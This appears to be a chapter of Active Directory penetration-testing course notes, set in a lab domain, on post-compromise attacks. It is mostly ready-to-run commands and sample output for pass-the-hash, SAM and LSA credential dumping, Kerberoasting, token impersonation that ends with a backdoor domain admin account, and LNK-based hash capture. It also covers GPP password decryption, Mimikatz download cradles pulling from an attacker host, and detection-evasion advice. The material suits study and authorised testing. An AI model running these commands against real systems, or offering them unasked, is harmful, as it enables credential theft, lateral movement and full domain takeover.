# Post-Compromise Attacks

After initial access and enumeration, these techniques allow lateral movement, privilege escalation, and credential harvesting within the Active Directory environment.

## Table of Contents
- [Pass-the-Hash Attacks](#pass-the-hash-attacks)
- [Credential Dumping](#credential-dumping)
- [Kerberoasting](#kerberoasting)
- [Token Impersonation](#token-impersonation)
- [LNK File Attacks](#lnk-file-attacks)
- [GPP/cPassword Attacks](#gppcpassword-attacks)
- [Mimikatz In-Memory Attacks](#mimikatz-in-memory-attacks)

---

## Pass-the-Hash Attacks

### Overview
Pass-the-Hash (PtH) allows you to authenticate using NTLM hashes without knowing the plaintext password. This is particularly useful when you can't crack the hash but have captured it.

### How It Works
Windows NTLM authentication accepts the hash directly:
```
Hash = NTLM hash (second part after the colon)
Format: username:RID:LM_hash:NTLM_hash
```

### Using CrackMapExec

#### Spray Hash Across Network
```bash
crackmapexec smb 192.168.1.0/24 -u fcastle -d MARVEL.local -p Password1

# Results show where user has access:
SMB    IP-DC      445    HYDRA-DC     [+] MARVEL.local\fcastle:Password1
SMB    IP-SPDR    445    SPIDERMAN    [+] MARVEL.local\fcastle:Password1 (Pwn3d!)
SMB    IP-PNSH    445    PUNISHER     [+] MARVEL.local\fcastle:Password1 (Pwn3d!)
```

**Note:** `(Pwn3d!)` means you have local admin rights on that machine.

#### Pass the Hash
```bash
crackmapexec smb 192.168.1.0/24 -u Administrator \
  -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f \
  --local-auth
```

**Flags:**
- `-u` - Username
- `-H` - Hash (format: LM:NTLM)
- `--local-auth` - Use local account (not domain)

### Dumping SAM with Pass-the-Hash

Once you identify machines where you have admin access:

```bash
crackmapexec smb 192.168.1.0/24 -u Administrator \
  -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f \
  --local-auth --sam
```

**Output:**
```
SMB    IP-PNSH    445    PUNISHER     [+] Dumping SAM hashes
SMB    IP-PNSH    445    PUNISHER     Administrator:500:aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f:::
SMB    IP-PNSH    445    PUNISHER     Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB    IP-PNSH    445    PUNISHER     frankcastle:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::
```

### Checking Shares
```bash
crackmapexec smb 192.168.1.0/24 -u Administrator \
  -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f \
  --local-auth --shares
```

### Dumping LSA Secrets
```bash
crackmapexec smb 192.168.1.0/24 -u Administrator \
  -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f \
  --local-auth --lsa
```

**LSA Secrets contain:**
- Machine account passwords
- Service account credentials
- Cached domain credentials
- DPAPI master keys
- Auto-logon passwords

### Using the lsassy Module

For in-memory password dumping (quieter than mimikatz on disk):

```bash
crackmapexec smb 192.168.1.0/24 -u Administrator \
  -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f \
  --local-auth -M lsassy
```

### CrackMapExec Database

All dumped credentials are stored in a local database:

```bash
cmedb

# Inside cmedb:
creds
hosts
```

---

## Credential Dumping

### Using secretsdump.py

#### Dump from Remote Machine
```bash
sudo python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  MARVEL.local/fcastle:'Password1'@IP-PNSH
```

**What it dumps:**
- SAM hashes (local accounts)
- Cached domain credentials (DCC2)
- LSA secrets
- Machine account credentials

#### Using Hash Instead of Password
```bash
sudo python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  Administrator@IP-PNSH \
  -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

### Example Output

```
[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xf05fe27131666c7f9c59465b8a8a8152

[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
frankcastle:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::

[*] Dumping cached domain logon information (domain/username:hash)
MARVEL.LOCAL/Administrator:$DCC2$10240#Administrator#c7154f935b7d1ace4c1d72bd4fb7889c
MARVEL.LOCAL/fcastle:$DCC2$10240#fcastle#e6f48c2526bd594441d3da3723155f6f

[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
MARVEL\PUNISHER$:aes256-cts-hmac-sha1-96:bdec7dd992225adff32cb2c6506cf341...
MARVEL\PUNISHER$:aes128-cts-hmac-sha1-96:ea8e6f409f21ecff8da29befaf69dee9
MARVEL\PUNISHER$:des-cbc-md5:52730837e0ef2975
MARVEL\PUNISHER$:aad3b435b51404eeaad3b435b51404ee:dff064e15f9824dd2415d6a01a7f2f9d:::

[*] DPAPI_SYSTEM 
dpapi_machinekey:0x7d0e17b6145ae2b5b13b9c8da5e8782d7cb96637
dpapi_userkey:0x73796a0a8baed59f506553466ff602d187843a83

[*] NL$KM
NL$KM:c5dfb257792cb5e3b9cbcf32bcf07e8966dd773052862033839f11df4575a21ee4302a9fcdb870bb400ca4be563fa0dd1d80f1eac7d73d81ff763d1ff2484711

[*] Cleaning up...
```

### Understanding the Output

**SAM Hashes:**
- Format: `username:RID:LM:NTLM`
- Use for local admin access via PtH

**Cached Credentials (DCC2):**
- Format: `$DCC2$iterations#username#hash`
- Slow to crack but contain domain passwords
- User logged in while disconnected from network

**LSA Secrets:**
- Machine account credentials
- DPAPI keys (for decrypting saved passwords)
- Service account passwords

---

## Kerberoasting

### Overview
Kerberoasting attacks service accounts that have Service Principal Names (SPNs) registered. Any domain user can request a service ticket, which is encrypted with the service account's password hash.

### How It Works

```
1. Enumerate accounts with SPNs
   ↓
2. Request TGS ticket for the service
   ↓
3. Ticket is encrypted with service account's NTLM hash
   ↓
4. Extract ticket from memory
   ↓
5. Crack offline with hashcat
```

### Finding Kerberoastable Accounts

```bash
sudo python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  MARVEL.local/fcastle:Password1 \
  -dc-ip IP-DC \
  -request
```

**Output:**
```
ServicePrincipalName                      Name        MemberOf
HYDRA-DC/SQLService.MARVEL.local:60111    SQLService  CN=Group Policy Creator Owners

$krb5tgs$23$*SQLService$MARVEL.LOCAL$MARVEL.local/SQLService*$4ed5b828a228926d79b99c1f98d99877$17250974e20e83b506c1a5033f9681207fadaf3f...
```

### Cracking Kerberoast Hashes

```bash
hashcat -m 13100 kerberos.txt /usr/share/wordlists/rockyou.txt

# Hash mode 13100 = Kerberos 5 TGS-REP etype 23
```

**Example result:**
```
$krb5tgs$23$*SQLService$MARVEL.LOCAL$...:MYpassw@rd
```

### Why Kerberoasting Works

**Common Issues:**
- Service accounts often have weak passwords
- Passwords rarely changed
- No account lockout for Kerberos requests
- Tickets can be cracked offline (no detection)

### OPSEC
- ✅ Low risk - normal Kerberos behavior
- ✅ No failed authentication attempts
- ✅ Tickets can be cracked offline
- ⚠️ Some EDR solutions detect unusual SPN requests

---

## Token Impersonation

### Overview
Token impersonation allows you to assume the identity of another user if their credentials are in memory on a compromised machine. This is particularly powerful when privileged users have active sessions.

### What Are Tokens?

**Delegation Tokens:**
- Created when user logs in (RDP, console login)
- Full credentials available
- Can be used anywhere on network

**Impersonation Tokens:**
- Created for network drive mounts, file shares
- Limited scope
- Can only be used locally

### Attack Prerequisites
1. Local admin on target machine
2. Meterpreter or similar shell
3. Target user has active session or cached credentials

### Attack Steps

#### 1. Get Meterpreter Shell on Target
```bash
# Using psexec
python3 psexec.py MARVEL/fcastle:'Password1'@IP-SPDR
```

Or via Metasploit:
```bash
msfconsole
use exploit/windows/smb/psexec
set payload windows/x64/meterpreter/reverse_tcp
set RHOSTS IP-SPDR
set SMBUser fcastle
set SMBPass Password1
set LHOST IP-ATK
run
```

#### 2. Load Incognito Module
```
meterpreter > load incognito
[*] Successfully loaded incognito
```

#### 3. List Available Tokens
```
meterpreter > list_tokens -u

Delegation Tokens Available
========================================
Font Driver Host\UMFD-0
Font Driver Host\UMFD-1
MARVEL\fcastle
NT AUTHORITY\LOCAL SERVICE
NT AUTHORITY\NETWORK SERVICE
NT AUTHORITY\SYSTEM
Window Manager\DWM-1

Impersonation Tokens Available
========================================
No tokens available
```

#### 4. Impersonate Token
```
meterpreter > impersonate_token MARVEL\\fcastle
[+] Delegation token available
[+] Successfully impersonated user MARVEL\fcastle

meterpreter > shell
C:\> whoami
marvel\fcastle
```

**Note:** Use double backslash `\\` when specifying domain\user

#### 5. Wait for Better Token

If no privileged users are logged in, wait or force authentication:

```
# Check periodically
meterpreter > list_tokens -u

# When admin logs in:
Delegation Tokens Available
========================================
MARVEL\Administrator     ← JACKPOT!
MARVEL\fcastle
NT AUTHORITY\SYSTEM
```

#### 6. Impersonate Administrator
```
meterpreter > impersonate_token MARVEL\\Administrator
[+] Delegation token available
[+] Successfully impersonated user MARVEL\Administrator

meterpreter > shell
C:\> whoami
marvel\administrator
```

### Creating Domain Admin Account

Once you have domain admin token:

```
C:\> net user /add hawkeye Password1 /domain
The command completed successfully.

C:\> net group "Domain Admins" hawkeye /ADD /DOMAIN
The command completed successfully.
```

### Verification

```bash
# From Kali, verify the new account works:
sudo python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  MARVEL.local/hawkeye:'Password1'@IP-PNSH
```

If this works, you've successfully created a persistent domain admin account!

### Reverting to Original Token
```
meterpreter > rev2self
[*] Reverting to original token
```

---

## LNK File Attacks

### Overview
LNK (Windows Shortcut) files can be weaponized to capture authentication when a user simply views a directory containing the malicious file (no click required).

### How It Works

```
1. Create malicious .lnk file
   ↓
2. File points to attacker's SMB share (for icon)
   ↓
3. Drop file in writable share
   ↓
4. When user browses folder (via Explorer)
   ↓
5. Windows automatically tries to load icon
   ↓
6. Sends NTLM authentication to attacker
   ↓
7. Responder captures the hash
```

### Prerequisites
- Writable file share (not just C$ or ADMIN$)
- Users who access the share

### Using CrackMapExec Slinky Module

```bash
crackmapexec smb IP-PNSH \
  -u fcastle \
  -p Password1 \
  -d MARVEL.local \
  -M slinky \
  -o NAME=urgent_report SERVER=IP-ATK
```

**Parameters:**
- `-M slinky` - Use slinky module
- `-o NAME=` - Name of the LNK file
- `-o SERVER=` - Attacker's IP

### Verify File Dropped

```bash
smbclient //IP-PNSH/ShareName$ -U 'MARVEL\fcastle%Password1' -c "recurse ON; ls *.lnk"
```

### Capture Authentication

#### 1. Configure Responder

Edit `/etc/responder/Responder.conf`:
```ini
WPAD = Off    # Turn off WPAD
```

#### 2. Start Responder
```bash
sudo responder -I eth0 -dPv
```

#### 3. Wait for User

When a user opens the share folder in Windows Explorer:

```
[SMB] NTLMv2-SSP Client   : IP-PNSH
[SMB] NTLMv2-SSP Username : MARVEL\Administrator
[SMB] NTLMv2-SSP Hash     : Administrator::MARVEL:1122334455667788:ABC123...
```

#### 4. Crack the Hash
```bash
hashcat -m 5600 lnk_hash.txt /usr/share/wordlists/rockyou.txt
```

### OPSEC
- ❌ High visibility - file is written to share
- ❌ File operations are logged
- ⚠️ Users may notice suspicious file
- ⚠️ Security-aware users will be suspicious

---

## GPP/cPassword Attacks

### Overview
Group Policy Preferences (GPP) allowed administrators to set local passwords via Group Policy. The passwords were encrypted with a **published key**, making them trivially decryptable.

### Historical Context
- Introduced in Windows Server 2008
- Patched in MS14-025 (May 2014)
- Still found in older environments
- Passwords stored in SYSVOL (readable by all domain users)

### Finding GPP Passwords

#### Method 1: Manual Search
```bash
# Mount SYSVOL
smbclient //IP-DC/SYSVOL -U 'MARVEL\fcastle%Password1'

# Look for XML files
smb: \> recurse ON
smb: \> ls *.xml
```

**Files to check:**
- `Groups.xml` - Local group mappings
- `Services.xml` - Service accounts
- `Scheduledtasks.xml` - Scheduled task accounts
- `DataSources.xml` - Database connection strings
- `Printers.xml` - Printer deployments
- `Drives.xml` - Mapped drive credentials

#### Method 2: Using CrackMapExec
```bash
crackmapexec smb IP-DC \
  -u 'fcastle' \
  -p 'Password1' \
  -d MARVEL.local \
  -M gpp_password
```

### Example XML Content

```xml
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}">
  <User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}">
    <Properties 
      userName="LocalAdmin" 
      cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
      changed="2015-01-01 12:00:00"/>
  </User>
</Groups>
```

### Decrypting cPassword

```bash
gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ

# Output: P@ssw0rd123
```

### Using Metasploit

```bash
msfconsole
use auxiliary/scanner/smb/smb_enum_gpp
set RHOSTS IP-DC
set SMBUser fcastle
set SMBPass Password1
set SMBDomain MARVEL
run
```

### Why This Works
Microsoft published the AES key used to encrypt the passwords:
- **Key:** `4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b`
- Anyone can decrypt with this key
- No way to securely store passwords in GPP

### Defense
- Patched in 2014, but legacy files may still exist
- Search and remove all GPP XML files with cpassword
- Use LAPS (Local Administrator Password Solution) instead

---

## Mimikatz In-Memory Attacks

### Overview
When you have local admin on a machine, you can use Mimikatz to extract credentials from memory (LSASS process).

### LSASS (Local Security Authority Subsystem Service)
**What it stores:**
- NTLM hashes
- Kerberos tickets (TGT, TGS)
- Plaintext passwords (if WDigest enabled)
- Cached domain credentials

### Getting Mimikatz on Target

#### Method 1: Download via certutil
```powershell
certutil -urlcache -f http://IP-ATK/mimikatz.exe mimikatz.exe
```

#### Method 2: Via PowerShell
```powershell
IEX(New-Object Net.WebClient).DownloadString('http://IP-ATK/Invoke-Mimikatz.ps1')
```

#### Method 3: Via Meterpreter
```
meterpreter > upload /path/to/mimikatz.exe C:\\Users\\Public\\mimikatz.exe
```

### Setting Up HTTP Server

On attacker machine:
```bash
# Host mimikatz for download
python3 -m http.server 80
```

### Running Mimikatz

#### 1. Execute Mimikatz
```powershell
C:\> .\mimikatz.exe
```

#### 2. Enable Debug Privilege
```
mimikatz # privilege::debug
Privilege '20' OK
```

**If you see "Privilege '20' OK":** You can proceed
**If you see error:** You don't have sufficient rights

#### 3. Dump Credentials

**Dump all:**
```
mimikatz # sekurlsa::logonpasswords
```

**Dump Kerberos tickets:**
```
mimikatz # sekurlsa::tickets
```

**Dump NTLM hashes:**
```
mimikatz # lsadump::sam
```

### Example Output

```
Authentication Id : 0 ; 996
Session           : Service from 0
User Name         : PUNISHER$
Domain            : MARVEL
Logon Server      : (null)
Logon Time        : 3/15/2026 10:23:45 AM
SID               : S-1-5-20
    msv :
     [00000003] Primary
     * Username : PUNISHER$
     * Domain   : MARVEL
     * NTLM     : dff064e15f9824dd2415d6a01a7f2f9d
    tspkg :
    wdigest :
     * Username : PUNISHER$
     * Domain   : MARVEL
     * Password : (null)
    kerberos :
     * Username : PUNISHER$
     * Domain   : MARVEL.LOCAL
     * Password : [REDACTED]
```

### OPSEC Considerations

| Action | Detection Risk | Why |
|--------|---------------|-----|
| Mimikatz on disk | ❌ Very High | AV signatures everywhere |
| Mimikatz in memory | ⚠️ Medium | Needs injection, may be detected |
| LSASS dump file | ⚠️ Medium | Process access to LSASS monitored |
| Remote LSASS dump | ✅ Lower | Less suspicious, done via native tools |

### Alternatives to Running Mimikatz Directly

#### Using lsassy (via CrackMapExec)
```bash
crackmapexec smb IP-PNSH \
  -u Administrator \
  -H aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f \
  --local-auth \
  -M lsassy
```

This extracts credentials without dropping mimikatz on disk.

---

## Attack Decision Tree

```
Got domain credentials?
├─ YES → Check for local admin rights (crackmapexec)
│   ├─ Admin on workstations → Token impersonation
│   ├─ Admin on servers → Check for cached admin sessions
│   └─ No admin anywhere → Try Kerberoasting
│
└─ NO → How did you get here? Go back to Initial Attack Vectors
```

### Prioritization

**Quick Wins (try first):**
1. Check BloodHound for shortest path
2. Kerberoast service accounts
3. Check for GPP passwords
4. Spray credentials across network

**Medium Effort:**
1. Token impersonation (requires timing)
2. LNK file attacks (requires user interaction)
3. Credential dumping (requires local admin)

**High Effort/Risk:**
1. Privilege escalation exploits
2. Kernel exploits
3. Application vulnerabilities

---

## Next Steps

After successful post-compromise attacks:
- If you gained Domain Admin → [Post-Domain Compromise](04-post-domain-compromise.md)
- If still working → Continue enumeration and lateral movement
- Document all findings and attack paths
- Prepare for reporting

---

[← Previous: Post-Compromise Enumeration](02-post-compromise-enumeration.md) | [Back to Main](README.md) | [Next: Post-Domain Compromise →](04-post-domain-compromise.md)
